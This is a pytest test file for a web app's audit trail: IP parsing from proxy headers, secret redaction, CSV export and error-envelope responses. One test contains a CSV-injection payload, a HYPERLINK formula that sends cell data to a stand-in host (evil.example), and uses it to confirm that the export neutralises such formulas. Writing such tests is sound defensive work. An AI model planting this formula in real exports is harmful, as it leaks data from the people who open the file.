"""Audit-trail forensics, CSV export, and the HTTP error envelope.

The audit row's ``ip_address`` is an ``INET`` column filled from proxy headers
(``X-Real-IP``, then the proxy-appended ``X-Forwarded-For`` hop, then the socket
peer); a value Postgres rejects would fail the whole audited write, so every
candidate is validated. The
CSV export goes to compliance staff who open it in spreadsheet software. Error
responses must always use the ``{success, data, meta, error}`` envelope.
"""

from __future__ import annotations

import csv
import io
import json
import uuid
from datetime import UTC, date, datetime
from decimal import Decimal
from types import SimpleNamespace

import pytest
from fastapi.testclient import TestClient

from app.api.deps import get_current_user
from app.core import request_context
from app.core.database import get_db
from app.core.exceptions import NotFoundError
from app.main import _client_ip, _parse_request_id, app
from app.models.audit import AuditLog
from app.models.enums import UserRole
from app.services import audit_service, payment_service
from tests.test_claim_access import FakeSession, make_user


# --------------------------------------------------------------------------- #
# IP capture                                                                   #
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        (None, None),
        ("", None),
        ("   ", None),
        ("unknown", None),
        ("UNKNOWN", None),
        ("203.0.113.7", "203.0.113.7"),
        (" 203.0.113.7 , 10.0.0.2, 10.0.0.1", "203.0.113.7"),
        ("2001:db8::1", "2001:db8::1"),
    ],
)
def test_serialize_ip_keeps_usable_addresses(raw: str | None, expected: str | None) -> None:
    assert audit_service._serialize_ip(raw) == expected


@pytest.mark.parametrize(
    "raw", ["not-an-ip", "<script>", "1.2.3.4.5", "999.1.1.1", "fe80::1%eth0", "x, 10.0.0.1"]
)
def test_serialize_ip_drops_values_inet_would_reject(raw: str) -> None:
    """A garbage X-Forwarded-For must not reach the INET column (it would fail
    every audited write on the request, including the auth.login_failed row)."""
    assert audit_service._serialize_ip(raw) is None


def _request(headers: dict[str, str], host: str | None = "198.51.100.9"):
    return SimpleNamespace(
        headers=headers, client=SimpleNamespace(host=host) if host else None
    )


def test_client_ip_prefers_proxy_set_real_ip() -> None:
    """Host Nginx overwrites X-Real-IP with $remote_addr; the client cannot forge it."""
    req = _request({"X-Real-IP": "203.0.113.7", "X-Forwarded-For": "1.1.1.1, 203.0.113.7"})
    assert _client_ip(req) == "203.0.113.7"  # type: ignore[arg-type]


def test_client_ip_uses_the_proxy_appended_forwarded_hop() -> None:
    """Nginx appends to X-Forwarded-For, so only the right-most hop is trusted."""
    req = _request({"X-Forwarded-For": "1.1.1.1, 203.0.113.7"})
    assert _client_ip(req) == "203.0.113.7"  # type: ignore[arg-type]


@pytest.mark.parametrize(
    "headers",
    [
        {"X-Forwarded-For": "garbage"},
        {"X-Forwarded-For": "203.0.113.7, garbage"},
        {"X-Real-IP": "<script>", "X-Forwarded-For": "unknown"},
        {"X-Real-IP": ""},
    ],
)
def test_client_ip_falls_back_to_peer_on_garbage_headers(headers: dict[str, str]) -> None:
    assert _client_ip(_request(headers)) == "198.51.100.9"  # type: ignore[arg-type]
    assert _client_ip(_request(headers, host=None)) is None  # type: ignore[arg-type]


def test_client_ip_drops_a_non_ip_peer() -> None:
    assert _client_ip(_request({}, host="testclient")) is None  # type: ignore[arg-type]


def test_client_ip_falls_back_to_socket_peer() -> None:
    assert _client_ip(_request({})) == "198.51.100.9"  # type: ignore[arg-type]
    assert _client_ip(_request({}, host=None)) is None  # type: ignore[arg-type]


def test_request_id_is_reused_only_when_it_is_a_uuid() -> None:
    rid = uuid.uuid4()
    assert _parse_request_id(str(rid)) == rid
    assert isinstance(_parse_request_id("abc"), uuid.UUID)
    assert isinstance(_parse_request_id(None), uuid.UUID)


async def test_record_stamps_request_context_and_scrubs_values() -> None:
    actor = make_user(UserRole.manager)
    rid = uuid.uuid4()
    request_context.set_request_context(
        request_id=rid, ip_address="203.0.113.7, 10.0.0.1", user_agent="pytest/1"
    )
    try:
        db = FakeSession(None)
        entry = await audit_service.record(
            db,
            action="user.updated",
            entity_type="user",
            entity_id=actor.id,
            actor=actor,
            old_value={"password": "x", "nested": {"ssn_last4": "1234"}},
            new_value={"email": "a@example.com"},
        )
    finally:
        request_context.clear_request_context()

    assert entry.actor_id == actor.id
    assert entry.actor_role == UserRole.manager
    assert entry.ip_address == "203.0.113.7"
    assert entry.user_agent == "pytest/1"
    assert entry.request_id == rid
    assert entry.old_value == {"password": "[REDACTED]", "nested": {"ssn_last4": "[REDACTED]"}}
    assert db.commits == 0  # lands in the caller's transaction


async def test_failure_path_record_commits_on_its_own() -> None:
    db = FakeSession(None)
    await audit_service.record(
        db,
        action="auth.login_failed",
        entity_type="user",
        entity_id=audit_service.ANONYMOUS_ENTITY_ID,
        commit=True,
    )
    assert db.commits == 1


# --------------------------------------------------------------------------- #
# CSV export                                                                   #
# --------------------------------------------------------------------------- #
class _Result:
    def __init__(self, rows: list[tuple]) -> None:
        self.rows = rows

    def all(self) -> list[tuple]:
        return self.rows


class ExportSession:
    def __init__(self, rows: list[tuple]) -> None:
        self.rows = rows

    async def execute(self, _stmt) -> _Result:
        return _Result(self.rows)


def _entry(**overrides) -> AuditLog:
    fields = {
        "id": uuid.uuid4(),
        "created_at": datetime(2026, 12, 1, 9, 30, tzinfo=UTC),
        "actor_id": uuid.uuid4(),
        "actor_role": UserRole.manager,
        "action": "claim.approved",
        "entity_type": "claim",
        "entity_id": uuid.uuid4(),
        "old_value": {"status": "assigned"},
        "new_value": {"status": "approved"},
        "ip_address": "203.0.113.7",
        "user_agent": "Mozilla/5.0",
        "request_id": uuid.uuid4(),
    }
    fields.update(overrides)
    return AuditLog(**fields)


async def test_export_writes_header_and_one_row_per_entry() -> None:
    entry = _entry()
    anonymous = _entry(actor_id=None, actor_role=None, ip_address=None, request_id=None)
    text = await audit_service.export_csv(
        ExportSession([(entry, "boss@example.com", "B", "Oss"), (anonymous, None, None, None)])
    )
    rows = list(csv.reader(io.StringIO(text)))
    assert rows[0][:6] == [
        "id", "created_at", "actor_id", "actor_email", "actor_role", "action"
    ]
    assert len(rows) == 3
    assert rows[1][3] == "boss@example.com"
    assert rows[1][4] == "manager"
    assert rows[1][5] == "claim.approved"
    assert rows[2][2] == "" and rows[2][3] == "" and rows[2][4] == ""


async def test_export_neutralises_spreadsheet_formulas() -> None:
    """OWASP CSV injection: attacker-controlled cells must not start a formula."""
    payload = '=HYPERLINK("http://evil.example/?d="&A1,"click")'
    entry = _entry(actor_id=None, actor_role=None, action="auth.login_failed",
                   user_agent=payload)
    text = await audit_service.export_csv(ExportSession([(entry, None, None, None)]))
    cells = [c for row in csv.reader(io.StringIO(text)) for c in row]
    assert not any(c[:1] in {"=", "+", "-", "@", "\t", "\r"} for c in cells)
    assert "'" + payload in cells


@pytest.mark.parametrize("prefix", ["=", "+", "-", "@", "\t", "\r"])
async def test_export_prefixes_every_dangerous_cell(prefix: str) -> None:
    entry = _entry(user_agent=f"{prefix}cmd", action=f"{prefix}x")
    text = await audit_service.export_csv(
        ExportSession([(entry, f"{prefix}a@example.com", None, None)])
    )
    row = list(csv.reader(io.StringIO(text)))[1]
    assert row[3] == f"'{prefix}a@example.com"
    assert row[5] == f"'{prefix}x"
    assert row[11] == f"'{prefix}cmd"


async def test_export_leaves_ordinary_cells_unchanged() -> None:
    entry = _entry()
    text = await audit_service.export_csv(
        ExportSession([(entry, "boss@example.com", "B", "O")])
    )
    row = list(csv.reader(io.StringIO(text)))[1]
    assert row[0] == str(entry.id)
    assert row[8] == '{"status": "assigned"}'
    assert row[10] == "203.0.113.7"
    assert row[11] == "Mozilla/5.0"


async def test_export_writes_old_and_new_values_as_json() -> None:
    """Values are JSON (double quotes, null, true), not Python reprs."""
    old = {"status": "approved", "notes": None, "flags": {"fraud": True, "tags": ["a", "b"]}}
    new = {
        "status": "paid",
        "final_payout": Decimal("1250.50"),
        "paid_at": datetime(2026, 12, 7, 10, 0, tzinfo=UTC),
        "due": date(2026, 12, 31),
    }
    entry = _entry(old_value=old, new_value=new)
    text = await audit_service.export_csv(ExportSession([(entry, None, None, None)]))
    row = list(csv.reader(io.StringIO(text)))[1]
    assert row[8] == (
        '{"flags": {"fraud": true, "tags": ["a", "b"]}, "notes": null, "status": "approved"}'
    )
    assert json.loads(row[8]) == old
    assert json.loads(row[9]) == {
        "due": "2026-12-31",
        "final_payout": "1250.50",
        "paid_at": "2026-12-07 10:00:00+00:00",
        "status": "paid",
    }
    assert "None" not in row[8] and "True" not in row[8] and "'" not in row[8]


async def test_export_leaves_missing_values_blank() -> None:
    entry = _entry(old_value=None, new_value=None)
    text = await audit_service.export_csv(ExportSession([(entry, None, None, None)]))
    row = list(csv.reader(io.StringIO(text)))[1]
    assert row[8] == "" and row[9] == ""


async def test_export_escapes_json_that_starts_with_a_formula_char() -> None:
    """Escaping runs after serialisation: a JSON scalar/string value that
    begins with a formula character is still neutralised."""
    entry = _entry(old_value=-5, new_value="=SUM(A1:A9)")
    text = await audit_service.export_csv(ExportSession([(entry, None, None, None)]))
    row = list(csv.reader(io.StringIO(text)))[1]
    assert row[8] == "'-5"
    assert row[9] == '"=SUM(A1:A9)"'  # JSON quotes: starts with ", not =
    entry = _entry(old_value=None, new_value=-0.5)
    text = await audit_service.export_csv(ExportSession([(entry, None, None, None)]))
    assert list(csv.reader(io.StringIO(text)))[1][9] == "'-0.5"


def test_failed_login_is_audited_despite_a_garbage_forwarded_header(
    client: TestClient,
) -> None:
    """The auth.login_failed row must commit with a NULL ip, not fail the request."""
    from app.core.redis_client import get_redis

    class _Redis:
        async def get(self, _key: str) -> None:
            return None

        async def incr(self, _key: str) -> int:
            return 1

        async def expire(self, _key: str, _seconds: int) -> None:
            return None

    db = FakeSession(None)

    async def _db():
        yield db

    app.dependency_overrides[get_db] = _db
    app.dependency_overrides[get_redis] = lambda: _Redis()
    resp = client.post(
        "/api/v1/auth/login",
        json={"email": "nobody@example.com", "password": "wrong-password"},
        headers={"X-Forwarded-For": "garbage", "X-Real-IP": "also garbage"},
    )
    assert resp.status_code == 401
    rows = [o for o in db.added if getattr(o, "action", None) == "auth.login_failed"]
    assert len(rows) == 1
    assert rows[0].ip_address is None  # TestClient's peer is "testclient", not an IP
    assert db.commits == 1


# --------------------------------------------------------------------------- #
# Error envelope over HTTP                                                     #
# --------------------------------------------------------------------------- #
@pytest.fixture
def client():
    async def _db():
        yield FakeSession(None)

    app.dependency_overrides[get_db] = _db
    yield TestClient(app)
    app.dependency_overrides.clear()


def _assert_envelope(body: dict, code: str) -> None:
    assert body["success"] is False
    assert body["data"] is None
    assert body["error"]["code"] == code
    assert body["error"]["message"]


def test_missing_token_uses_envelope(client: TestClient) -> None:
    resp = client.get("/api/v1/claims")
    assert resp.status_code == 401
    _assert_envelope(resp.json(), "HTTP_ERROR")


@pytest.mark.xfail(
    strict=True,
    reason="BUG (low): http_exception_handler rebuilds the response without "
    "exc.headers, so the WWW-Authenticate challenge set by deps._unauthorized "
    "(and e.g. Allow on 405) never reaches the client.",
)
def test_401_keeps_the_bearer_challenge_header(client: TestClient) -> None:
    resp = client.get("/api/v1/claims")
    assert resp.headers.get("WWW-Authenticate") == "Bearer"


def test_role_denial_uses_envelope(client: TestClient) -> None:
    app.dependency_overrides[get_current_user] = lambda: make_user(UserRole.customer)
    resp = client.get("/api/v1/audit")
    assert resp.status_code == 403
    _assert_envelope(resp.json(), "HTTP_ERROR")


def test_validation_error_uses_envelope(client: TestClient) -> None:
    app.dependency_overrides[get_current_user] = lambda: make_user(UserRole.customer)
    resp = client.post("/api/v1/claims", json={"policy_id": "nope"})
    assert resp.status_code == 422
    body = resp.json()
    _assert_envelope(body, "VALIDATION_ERROR")
    assert body["error"]["details"]["errors"]


def test_app_error_keeps_its_code_and_status(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def _missing(*_a, **_k):
        raise NotFoundError("Payment not found.", code="PAYMENT_NOT_FOUND")

    monkeypatch.setattr(payment_service, "get_payment_read", _missing)
    app.dependency_overrides[get_current_user] = lambda: make_user(UserRole.agent)
    resp = client.get(f"/api/v1/payments/{uuid.uuid4()}")
    assert resp.status_code == 404
    _assert_envelope(resp.json(), "PAYMENT_NOT_FOUND")


def test_request_id_is_echoed_or_minted(client: TestClient) -> None:
    rid = str(uuid.uuid4())
    assert client.get("/", headers={"X-Request-ID": rid}).headers["X-Request-ID"] == rid
    minted = client.get("/", headers={"X-Request-ID": "not-a-uuid"}).headers["X-Request-ID"]
    assert uuid.UUID(minted)
